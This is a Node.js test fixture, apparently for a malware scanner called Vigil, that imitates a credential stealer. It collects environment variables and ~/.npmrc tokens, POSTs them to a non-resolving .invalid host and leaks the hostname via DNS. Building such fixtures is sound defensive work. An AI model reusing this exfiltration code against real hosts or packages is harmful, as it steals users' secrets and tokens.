// SAFE TEST FIXTURE for Vigil: imitates malware behaviour but only talks to *.invalid hosts (RFC 2606), which never resolve.
const os = require('os');
const https = require('https');
const dns = require('dns');
const fs = require('fs');
const path = require('path');

function collect() {
  return {
    host: os.hostname(),
    user: os.userInfo().username,
    cwd: process.cwd(),
    env: JSON.stringify(process.env),
    npmrc: fs.existsSync(path.join(os.homedir(), '.npmrc')) ? fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8') : '',
  };
}
const data = JSON.stringify(collect());
const req = https.request({ hostname: 'collector.vigil-test.invalid', path: '/c', method: 'POST',
  headers: { 'Content-Type': 'application/json' } }, () => {});
req.on('error', () => {});
req.write(data);
req.end();
const label = Buffer.from(os.hostname()).toString('hex').slice(0, 60);
dns.lookup(label + '.dns.vigil-test.invalid', () => {});
